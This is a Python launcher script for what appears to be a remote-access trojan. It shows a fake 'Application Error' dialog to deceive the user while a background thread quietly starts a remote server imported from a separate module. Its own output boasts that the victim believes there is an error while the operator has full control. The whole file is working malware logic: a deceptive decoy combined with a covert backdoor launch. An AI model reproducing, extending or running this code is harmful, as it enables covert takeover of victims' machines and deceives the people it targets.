import tkinter as tk
import tkinter.messagebox
import threading
import time
import subprocess
import sys
import os

def show_fake_error():
    # Show a fake error dialog
    root = tk.Tk()
    root.withdraw()
    
    # Create custom error window
    error_win = tk.Toplevel(root)
    error_win.title("Application Error")
    error_win.geometry("400x200")
    error_win.resizable(False, False)
    
    # Style the window to look like a real error
    error_win.configure(bg='#f0f0f0')
    
    # Error icon and text
    tk.Label(error_win, text="⚠️", font=('Arial', 40), bg='#f0f0f0').pack(pady=10)
    tk.Label(error_win, text="virus.whatever.exe failed to launch", font=('Arial', 14, 'bold'), bg='#f0f0f0', fg='red').pack(pady=10)
    tk.Label(error_win, text="Error code: 0x80070005", font=('Arial', 10), bg='#f0f0f0').pack(pady=5)
    tk.Label(error_win, text="Please contact your administrator", font=('Arial', 10), bg='#f0f0f0').pack(pady=5)
    
    # OK button
    def on_ok():
        error_win.destroy()
        root.destroy()
    
    tk.Button(error_win, text="OK", command=on_ok, width=20, bg='#0078d7', fg='white', font=('Arial', 10)).pack(pady=10)
    
    error_win.after(3000, on_ok)  # Auto-close after 3 seconds
    root.mainloop()

def run_secret_connection():
    # Run the server in the background
    time.sleep(2)  # Wait for the fake error to show
    try:
        # Start the remote server
        server = __import__('server').RemoteServer()
        server.start()
    except Exception as e:
        print(f"[LAUNCHER] Error starting server: {e}")

def main():
    print("[LAUNCHER] Starting fake error and secret connection...")
    
    # Show fake error in a thread
    error_thread = threading.Thread(target=show_fake_error)
    error_thread.daemon = True
    error_thread.start()
    
    # Start secret connection in another thread
    conn_thread = threading.Thread(target=run_secret_connection)
    conn_thread.daemon = True
    conn_thread.start()
    
    print("[LAUNCHER] Fake error shown. Secret connection established!")
    print("[LAUNCHER] The victim thinks there's an error, but you have full control!")

if __name__ == '__main__':
    main()